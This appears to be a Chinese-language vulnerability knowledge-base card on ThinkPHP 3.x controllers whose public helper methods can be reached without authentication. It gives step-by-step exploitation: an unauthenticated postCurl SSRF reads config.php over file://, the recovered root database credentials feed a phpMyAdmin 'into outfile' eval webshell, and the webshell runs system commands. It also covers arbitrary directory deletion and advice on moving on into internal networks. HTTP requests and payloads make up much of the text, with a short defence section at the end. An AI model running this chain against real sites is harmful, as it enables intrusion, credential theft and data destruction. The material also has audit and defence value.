---
id: web-php-framework-thinkphp3-public-helper-unauth-curl-file-config
title: ThinkPHP 3.x 控制器 public 辅助方法可被 URL 直接路由：未授权 postCurl SSRF file:// 读 config.php 到 into outfile getshell
type: scenario
domain: web
path: web/php/framework
technique: thinkphp3-public-method-unauth-curl-ssrf-config-read
tags:
- php
- thinkphp
- code-audit
- missing-authz
- ssrf
- curl
- file-scheme
- credential
- into-outfile
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V960
  verified_at: '2026-11-18T07:23:17+08:00'
  notes: 已对照原文与图2/4/5/6核对：THINK_VERSION 3.1.3、Modules/Index Action 结构、postCurl public 继承、EXP 路由 Index/Search/postcurl + file:// 读 config.php 回显 DB_USER/DB_PWD(root/123456789@abc)、phpMyAdmin into outfile D:/WWW/1.php 均一致；SystemAction 等 extends Action 未授权与 rmdirr public 目录删除与原文一致。与后台 curl_get 读配置卡入口不同（本卡未授权+TP3方法路由），非重复。未执行 PoC
url: /docs/web/php/framework/web-php-framework-thinkphp3-public-helper-unauth-curl-file-config/
draft: false
kb_aliases:
- ThinkPHP3 public 方法未授权调用
- postCurl 未授权 SSRF
- TP3 任意 public 方法路由
- 控制器未继承鉴权基类
- curl file:// 读 config.php
- 代码审计 getshell 链
---

## 一句话结论

ThinkPHP 3.x 的 Action 路由会把控制器里所有 public 方法都当外部操作暴露，若开发者把 `curl` 辅助函数（如 `postCurl($url,$post_data)`）写成 public 并放在基类里，未认证攻击者即可直接访问 `/Index/Search/postcurl`，用 `url=file://.../App/Conf/config.php` 让服务端读取并回显数据库配置；再拿 `root` 凭据登录 phpMyAdmin 执行 `select '<?php ...?>' into outfile` 落地 WebShell。同一审计模式下，未继承鉴权基类的后台控制器（如 `SystemAction extends Action` 而非 `extends PublicAction`）还会整类未授权暴露，`rmdirr` 等 public 方法可被直接调用。

## 原理

- **TP3 的方法级路由**：`/index.php/<模块>/<控制器>/<操作>` 中「操作」对应 Action 类的 public 方法，框架用反射调用；方法只要是 public 就对外可达，与它是否被设计成页面操作无关。因此写在基类 `PublicAction` 里的内部 helper（`getCurl`、`postCurl`、`login_get`、`get_content`）被所有子控制器继承后全部变成未授权 Web 入口。`private` 修饰的 helper 则不可直接调用（原文项目一的 `httpGet` 因此跳过）。
- **未授权 + 回显的 SSRF**：`postCurl($url,$post_data)` 内部 `curl_setopt($ch, CURLOPT_URL, $url)` 后 `print_r($output)` 回显响应。两个参数都可从 GET 传入，`libcurl` 默认支持 `file://`，于是 `url=file://D:\WWW\...\App\Conf\config.php` 即把服务端本地文件内容打印到响应中；这不是浏览器端 CSRF，而是服务端发起的未授权 SSRF/任意文件读取。
- **鉴权基类失效**：`PublicAction::_initialize()` 用 `session("name")` 判断登录并 redirect，但鉴权依赖「子类继承基类」；`CommentAction`、`NewsAction`、`OrderAction`、`SystemAction` 等直接 `extends Action`，`_initialize` 不会执行，后台功能整类未授权可达。`SystemAction::rmdirr()` 是 public 且递归删除目录，可被外部直接调用删除任意目录。
- **凭据到 RCE**：读到的 `config.php` 含 `DB_USER`/`DB_PWD`（原文 root/123456789@abc）。phpMyAdmin 可直接登录，MySQL root 用 `select '<?php eval($_GET[0]);?>' into outfile 'D:\\WWW\\1.php'` 写 WebShell（`secure_file_priv` 为空且 FILE 权限满足时成立）。
- **路径获取**：config.php 的绝对路径由 ThinkPHP debug 报错页泄露（异常堆栈给出应用目录），确保 file:// 使用可解析的绝对路径。

## 触发条件

- ThinkPHP 3.x 项目，控制器/基类中存在 public 的 curl/文件处理 helper（或其它危险 public 方法）；
- 后台/敏感控制器未统一继承鉴权基类，`_initialize` 鉴权被绕过；
- libcurl 支持 `file://`（常见默认编译）；
- 读到的数据库账号具备 FILE 权限，`secure_file_priv` 允许写入 Web 目录（或可经 phpMyAdmin 导入其它方式写文件）。

## 利用步骤

1. 审计路由与控制器：拉取源码（如根目录备份 `www.rar` 泄露）或黑盒枚举，确认 ThinkPHP 版本（`runtime.php` 中 `THINK_VERSION`）与控制器/方法列表；
2. 找出所有 `extends Action` 而非鉴权基类的后台控制器，以及基类中 public 的 curl helper；
3. 直接请求 `postCurl`：`/index.php/Index/Search/postcurl?url=file://<绝对路径>/App/Conf/config.php&post_data=1`，从回显拿到 DB 账号密码（绝对路径可用 debug 报错获得）；
4. 登录 phpMyAdmin，执行 `select '<?php eval($_GET[0]);?>' into outfile '<webroot>/1.php';`；
5. 访问 `http://target/1.php?0=phpinfo();` 确认执行，再用 `?0=system('whoami');`；
6. 变体：对未授权的 `SystemAction::rmdirr` 直接传目录参数（如 `/index.php/Admin/System/rmdirr?dirname=<path>`）删除任意目录。
7. 后续：从数据库捞明文口令登录 VPN/其它系统，继续内网（原文 VPN 无隔离）。

## PoC

```http
# 1) 未授权 SSRF 读取数据库配置（file:// 绝对路径）
GET /wx_xxxxxx_rtm/index.php/Index/Search/postcurl?url=file://D:\WWW\wx_xxxxxx_rtm\App\Conf\config.php&post_data=1 HTTP/1.1
Host: target
# 回显中包含：
#   'DB_USER' => 'root',
#   'DB_PWD'  => '123456789@abc',

# 2) phpMyAdmin 登录后写 WebShell
select '<?php eval($_GET[0]);?>' into outfile 'D:\\WWW\\1.php';

# 3) 验证
GET /1.php?0=phpinfo();
GET /1.php?0=system('whoami');
```

未授权目录删除变体：

```text
GET /index.php/Admin/System/rmdirr?dirname=<目标目录>
```

## 变体与关联

- 同模式的不同 sink：`getCurl` 无回显时可配合写入型接口外带；`login_get/get_content` 携带 cookie 文件参数可读写服务端文件；`rmdirr` 任意目录删除可用于删除安装锁、触发重装等。
- ThinkPHP 5 中也有同类的"未鉴权公共控制器/trait 控制器"审计模式（可参考既有 trait 控制器未授权 CRUD 卡）；TP5 的 `s` 参数、invokefunction 等 RCE 与本卡无关。
- 与"后台登录后 curl_get 读 config.php"的 CMS 卡对比：本卡无需登录，入口是 TP3 的方法级路由；该 CMS 卡依赖后台会话。两者同 sink（curl file:// 读配置），入口与触发条件不同。
- 与"源码备份泄露 → 凭据"类卡关联：本案例的源码正是从根目录 `www.rar` 备份获得，备份泄露是审计入口。

## 检测与防御

- 框架层：Action 类的内部 helper 一律 `private/protected`；后勤/敏感控制器统一继承鉴权基类，并在基类之外加方法级白名单（只允许显式声明的 action）。
- 全局：所有 curl/文件函数禁用 `file://` 等危险协议（`CURLOPT_PROTOCOLS = CURLPROTO_HTTP|CURLPROTO_HTTPS`），URL 做白名单校验；
- 数据库：应用账号最小权限、禁止 FILE，`secure_file_priv` 指向受控目录；phpMyAdmin 不对公网开放、root 禁止远程/弱口令；
- 部署：移除 Web 根下的源码/备份包（`www.rar` 等），关闭生产 debug 错误回显；
- 审计：监控对 `postcurl`/`getcurl` 等非业务方法的访问、`file://` 参数、异常 `into outfile` 与后台未登录会话访问日志。
